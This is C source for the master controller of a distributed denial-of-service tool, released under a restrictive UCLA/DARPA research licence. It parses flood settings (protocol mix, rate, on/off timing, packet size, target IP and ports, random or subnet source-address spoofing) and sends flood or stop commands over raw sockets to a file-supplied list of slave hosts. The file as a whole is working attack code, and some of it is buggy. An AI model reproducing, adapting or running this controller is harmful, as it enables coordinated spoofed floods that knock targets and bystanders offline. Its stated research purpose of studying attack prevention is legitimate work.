/* THIS TOOL WAS DESIGNED AND BUILT AT UCLA USING
 * DARPA FUNDING TO SUPPORT RESEARCH INTO 
 * PREVENTION OF NETWORK ATTACKS. THE LICENSEE 
 * PROMISES TO USE THIS TOOL SOLELY FOR THIS
 * PURPOSE. IN PARTICULAR, THE LICENSEE PROMISES
 * NOT TO USE THE TOOL TO PROBE, ATTACK, OR
 * INVESTIGATE ANY MACHINE THAT DOES NOT BELONG 
 * TO HIM. ANY MISUSE OF THIS TOOL IS COMPLETELY
 * THE RESPONSIBILITY OF THE LICENSEE. UCLA AND
 * DARPA HAVE NO RESPONSIBILITY FOR SUCH MISUSE.
 *
 * FURTHER, THE LICENSEE PROMISES NOT TO DISTRIBUTE
 * THIS TOOL BEYOND HIS OWN FACILITY WITHOUT
 * PRIOR PERMISSION FROM UCLA. THE LICENSEE
 * ALSO PROMISES TO TAKE REASONABLE PRECAUTIONS 
 * NOT TO ALLOW THE TOOL TO BE RELEASED ACCIDENTALLY
 * OR AS A RESULT OF A SUCCESSFUL ATTACK ON HIS MACHINES.
 *
 * QUESTIONS OR COMMENTS? PLEASE CONTACT THE AUTHOR:
 *     Jelena Mirkovic (sunshine@cs.ucla.edu)  
 */

#include <errno.h>
#include <stdio.h>
#include <stdlib.h>
#include <netinet/in.h>
#include <sys/socket.h>
#include <sys/types.h>

#include "constants.h"

/* File that contains slave IPs */
char slavefile[255];

/* Slave array */
unsigned long slaves[MAX_SLAVES];
int nslaves = 0;

/* For stopping floods */
int stop = FALSE;

/* File that contains target port numbers */
char portfile[255];

/* Port array */
unsigned long ports[MAX_PORTS];
unsigned long sports_start[MAX_PORTS];
unsigned long sports_end[MAX_PORTS];
int nports = 0;

/******* Set parameters to default values *******/
/* Percentage of different traffic */
double tcp = TCP, udp = UDP, icmp = ICMP;
/* Sending rate */
int prate = RATE;
/* Traffic dynamics */
int dynamics = ON;
int po,pf,go,gf;
/* Packet size */
int pktsize = PKTSIZE;
int pmin,pmax;
/* Spoofing */
int spoofing = NONE;
char pref[17];
int plen;
/* Target of the attack */
char* target = NULL;
/* Target ports */
int port = RANDOM;

/******* Function prototypes *******/
void parse_input(int, char**);
void deliver_command(unsigned long);
void parse_ports();
int main_master(int,char**);

/* This parses input and initializes different parameters */
void parse_input(int argc, char** argv)
{
  int i;
  stop = FALSE;
  for (i=0;i<argc;i++)
    {
      /* Take out traffic type */
      if (!strcmp(argv[i],"-t"))
	{
	  if (i+1<argc && !strcmp(argv[i+1],"TCP"))
	    {
	      tcp = 1;
	      udp = 0;
	      icmp = 0;
	      i++;
	    }
	  else if (i+1<argc && !strcmp(argv[i+1],"UDP"))
	    {
	      tcp = 0;
	      udp = 1;
	      icmp = 0;
	      i++;
	    }
	  else if (i+1<argc && !strcmp(argv[i+1],"ICMP"))
	    {
	      tcp = 0;
	      udp = 0;
	      icmp = 1;
	      i++;
	    }
	  else if (i+3<argc)
	    {
	      tcp = strtod(argv[i+1],NULL);
	      udp = strtod(argv[i+2],NULL);
	      icmp = strtod(argv[i+3],NULL);
	      
	      /* Normalize values, detect all zeros case */
	      if (tcp + udp + icmp == 0)
		{
		  fprintf(stderr,"Zero parameter values -t %f %f %f\n",
			  tcp,udp,icmp);
		  exit(1);
		}
	      else
		{
		  tcp = tcp/(tcp+udp+icmp);
		  udp = udp/(tcp+udp+icmp);
		  icmp = icmp/(tcp+udp+icmp);
		}
	      i += 3;
	    }
	  else
	    usage("traffic type", argv[0]);
	}
      else if (!strcmp(argv[i],"-d"))
	{
	  if (i+1<argc && !strcmp(argv[i+1],"ON"))
	    {
	      dynamics = ON;
	      i++;
	    }
	  else if (i+3<argc && !strcmp(argv[i+1],"OF"))
	    {
	      dynamics = ONOFF;
	      po = atoi(argv[i+2]);
	      pf = atoi(argv[i+3]);
	      if (po <= 0 || pf <= 0)
		{
		  fprintf(stderr,"Invalid parameter values -d OF %s %s\n",
			  argv[i+2],argv[i+3]);
		  exit(1);
		}
	      i += 3;
	    }
	  else if (i+2<argc && !strcmp(argv[i+1],"GON"))
	    {
	      dynamics = GON;
	      go = atoi(argv[i+2]);
	      if (go <= 0)
		{
		  fprintf(stderr,"Invalid parameter value -d GO %s\n",
			  argv[i+2]);
		  exit(1);
		}
	      i += 2;
	    }
	  else if (i+5<argc && !strcmp(argv[i+1],"GOF"))
	    {
	      dynamics = GONOFF;
	      go = atoi(argv[i+2]);
	      po = atoi(argv[i+3]);
	      gf = atoi(argv[i+4]);
	      pf = atoi(argv[i+5]);
	      if (po <= 0 || pf <= 0 || go <= 0 || gf <= 0)
		{
		  fprintf(stderr,"Invalid parameter values -d GOF %s %s %s %s\n",
			  argv[i+2], argv[i+3], argv[i+4], argv[i+5]);
		  exit(1);
		}
	      i += 5;
	    }
	  else
	    usage("rate dynamics", argv[0]);
	}
      else if(!strcmp(argv[i],"-s"))
	{
	  if (i+1<argc && !strcmp(argv[i+1],"RANDOM"))
	    {
	      spoofing = RANDOM;
	      i++;
	    }
	  else if (i+3<argc && !strcmp(argv[i+1],"SUBNET"))
	    {
	      plen = atoi(argv[i+3]);  
	      if (isIPaddr(argv[i+2]) && plen >= 0 && plen < 33)
		{
		  strcpy(pref,argv[i+2]);
		  spoofing = SUBNET;
		  i++;
		}
	      else
		{
		  fprintf(stderr,"Invalid parameter value -s SUBNET %s %s \n",
			  argv[i+2],argv[i+3]);
		  exit(1);
		}
	    }
	  else if (i+1<argc && !strcmp(argv[i+1],"NONE"))
	    {
	      spoofing = NONE;
	      i++;
	    }
	  else
	    usage("spoofing", argv[0]);
	}
      else if(!strcmp(argv[i],"-p"))
	{
	  if (i+3<argc && !strcmp(argv[i+1],"VAR"))
	    {
	      pktsize = VAR;
	      pmin = atoi(argv[i+2]);
	      pmax = atoi(argv[i+3]);
	      if (pmin <=0 || pmax <=0 || pmin >= pmax)
		{
		  fprintf(stderr,"Invalid parameter values -p %s %s \n",
			  argv[i+2],argv[i+3]);
		  exit(1);
		}
	    }
	  else if (i+1<argc)
	    {
	      pktsize = atoi(argv[i+1]);
	      if (pktsize <= 0 && pktsize > 65515)
		{
		  fprintf(stderr,"Invalid parameter value -p %s \n",
			  argv[i+1]);
		  exit(1);
		}
	    }
	  else
	    usage("packet size", argv[0]);
	}
      else if(!strcmp(argv[i],"-T"))
	{
	  if (i+1<argc && isIPaddr(argv[i+1]))
	    {
	      target = malloc(strlen(argv[i+1]));
	      strcpy(target,argv[i+1]);
	    }
	  else
	    usage("target IP", argv[0]);
	}
      else if(!strcmp(argv[i],"-F"))
	{
	  if (i+1<argc)
	    strcpy(slavefile,argv[i+1]);
	  else 
	    usage("slave file name", argv[0]);
	}
      else if(!strcmp(argv[i],"-P"))
	{
	  if (i+2<argc && !strcmp(argv[i+1],"FIX"))
	    {
	      port = FIX;
	      strcpy(portfile,argv[i+2]);
	    }
	  else if (i+1<argc && !strcmp(argv[i+1],"RANDOM"))
	    port = RANDOM;
	  else 
	    usage("target port", argv[0]);
	}
      else if(!strcmp(argv[i],"STOP"))
	stop = TRUE;
      else if(!strcmp(argv[i],"-r"))
	{
	  if (i+1<argc)
	    {
	      prate = atoi(argv[i+1]);
	      if ((pktsize && (prate <= pktsize)) || (prate < pmin))
		{
		  fprintf(stderr,"Rate %d too small\n",prate);
		  exit(1);
		}
	    }
	  else 
	    usage("rate", argv[0]);
	}
    }
}

/* Function that delivers command to the slave through UDP */
void deliver_command(unsigned long slave)
{
  char data[255];
  struct sockaddr_in sin;
  int ssock,i;

  /* Build command packet */
  if (stop == TRUE)
    sprintf(data,"STOP   \n");
  else
    {
      sprintf(data,"%lf %lf %lf %d\n",tcp,udp,icmp,prate);      
      if (dynamics == ON)
	sprintf(data+strlen(data),"ON \n");
      else if (dynamics == ONOFF)
	sprintf(data+strlen(data),"OF %d %d \n",po,pf);
      else if (dynamics == GON)
	sprintf(data+strlen(data),"GON %d \n",go);
      else 
	sprintf(data+strlen(data),"GOF %d %d %d %d \n",go,po,gf,pf);
      if (spoofing == RANDOM)
	sprintf(data+strlen(data),"RANDOM \n");
      else if (spoofing == SUBNET)
	sprintf(data+strlen(data),"SUBNET %ld %d \n",inet_addr(pref),plen);
      else
	sprintf(data+strlen(data),"NONE \n");
      if (pktsize != VAR)
	sprintf(data+strlen(data),"%d \n",pktsize);
      else
	sprintf(data+strlen(data),"VAR %d %d \n",pmin,pmax);
      sprintf(data+strlen(data),"%ld \n",inet_addr(target));
      if (port == FIX)
	{
	  sprintf(data+strlen(data),"FIX ");
	  for(i=0;i<nports;i++)
	    sprintf(data+strlen(data),"%d %d %d",ports[i], sports_start[i], sports_end[i]);
	}
      else
	sprintf(data+strlen(data),"RANDOM ");
    }
  data[strlen(data)] = 0;
      
  sin.sin_family = AF_INET;
  sin.sin_addr.s_addr = slave;
  sin.sin_port = SLAVE_PORT;

  ssock = socket (AF_INET, SOCK_RAW, UDP);

  if (sendto (ssock, data, strlen(data), 0, (struct sockaddr *) &sin, sizeof (sin)) < 0)
    perror ("sendto");
  close (ssock);
}

/* Take out slave IP addresses and store them in slaves array */
void parse_slaves()
{
  char address[255];
  FILE* sfile = fopen(slavefile,"r");
  if (!sfile)
    {
      fprintf(stderr,"No slave file found %s\n",slavefile);
      exit(1);
    }
  else 
    while(TRUE)
      {
	fscanf(sfile,"%s",address);
	if (feof(sfile))
	  break;
	if (isIPaddr(address))
	  slaves[nslaves++] = inet_addr(address);
	if (nslaves == MAX_SLAVES)
	  {
	    fprintf(stderr,"Maximum number of slaves exceeeded, only first %d slaves will be contacted\n",MAX_SLAVES);
	    break;
	  }
      }
}

/* Take out port numbers from the file and store them in ports array */
void parse_ports()
{
  char temp[255];
  FILE* pfile = fopen(portfile,"r");
  if (!pfile)
    {
      fprintf(stderr,"No port file found %s\n",portfile);
      exit(1);
    }
  else 
    while(TRUE)
      {
	fscanf(pfile,"%s",temp);
       	printf("%s %d\n",temp,isport(temp));
	if (feof(pfile))
	  break;
	if (isport(temp))
	  ports[nports] = atoi(temp);
	fscanf(pfile,"%s",temp);
	printf("%s %d\n",temp,isport(temp));
	if (feof(pfile))
	  break;
	if (isport(temp))
	  sports_start[nports] = atoi(temp);
	fscanf(pfile,"%s",temp);
	printf("%s %d\n",temp,isport(temp));
	if (feof(pfile))
	  break;
	if (isport(temp))
	  sports_end[nports++] = atoi(temp);
	printf("ports %d\n",nports);
	if (nports == MAX_PORTS)
	  {
	    fprintf(stderr,"Maximum number of ports exceeeded, only first %d will be flooded\n",MAX_PORTS);
	    break;
	  }
      }
}

/* Main program that takes values out of command line 
   and sends them to slaves for execution. */
int main_master (int argc, char ** argv)
{
  int i;
  parse_input(argc,argv);

  /* Check if target was given or not */
  if (target == NULL)
    usage("target IP", argv[0]);
  if (port == FIX)
    parse_ports();
  parse_slaves();
  for (i=0;i<nslaves;i++)
    deliver_command(slaves[i]);
  return 0;
}
















